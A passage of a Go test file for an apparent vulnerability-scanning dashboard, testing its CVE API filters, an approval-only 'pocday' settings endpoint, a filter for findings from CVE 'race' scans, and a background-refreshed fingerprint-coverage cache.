	if w, _ := doJSON(r, http.MethodGet, "/api/cves?run=bogus", ""); w.Code != http.StatusBadRequest {
		t.Fatalf("bogus run filter: %d", w.Code)
	}
}

// Scheduled auto-race and the agent's validation of race hits are gone: their
// old switches are no longer accepted.
func TestPocdaySettingsOnlyApproval(t *testing.T) {
	withTestDB(t)
	r := findingsRouter()
	r.PUT("/api/pocday/settings", apiPocdaySettings)
	for _, body := range []string{`{"auto_race":true}`, `{"auto_validate":true}`, `{}`} {
		if w, _ := doJSON(r, http.MethodPut, "/api/pocday/settings", body); w.Code != http.StatusBadRequest {
			t.Errorf("%s: %d, want 400", body, w.Code)
		}
	}
	w, out := doJSON(r, http.MethodPut, "/api/pocday/settings", `{"approval":true}`)
	if _, counts := out["poc_by_state"].(map[string]any); w.Code != http.StatusOK || out["enabled"] != false || !counts {
		t.Fatalf("approval on: %d %v", w.Code, out)
	}
}

// "CVE race passes" in the Findings source filter.
func TestFindingsRaceSourceFilter(t *testing.T) {
	withTestDB(t)
	for _, f := range []*db.Finding{
		{Title: "race hit", Host: "a.acme.com", ScanID: "race-cve-2026-1-1", Module: "nuclei", FKey: "k1"},
		{Title: "sweep hit", Host: "b.acme.com", ScanID: "scan-9", Module: "nuclei", FKey: "k2"},
	} {
		if err := db.CreateFinding(f); err != nil {
			t.Fatal(err)
		}
	}
	rows, total, err := db.ListFindings(db.FindingFilter{Module: "race"})
	if err != nil || total != 1 || rows[0].Title != "race hit" {
		t.Fatalf("race filter: %d %v %v", total, rows, err)
	}
}

// An old count is given at once and replaced in the background: the page of
// CVEs does not wait for a count over every host.
func TestFingerprintCoverageDoesNotKeepThePageWaiting(t *testing.T) {
	withTestDB(t)
	set := func(s db.FingerprintCoverageStats, at time.Time) {
		fpCoverageMu.Lock()
		defer fpCoverageMu.Unlock()
		fpCoverageCache, fpCoverageAt, fpCoverageBusy = s, at, false
	}
	t.Cleanup(func() { set(db.FingerprintCoverageStats{}, time.Time{}) })
	set(db.FingerprintCoverageStats{Live: 77}, time.Now().Add(-time.Hour))
	if got := fingerprintCoverageCached(); got.Live != 77 {
		t.Fatalf("the last count must come at once: %+v", got)
	}
	for end := time.Now().Add(10 * time.Second); fingerprintCoverageCached().Live == 77; time.Sleep(10 * time.Millisecond) {
		if time.Now().After(end) {
			t.Fatal("the count was not renewed")
		}
	}
}
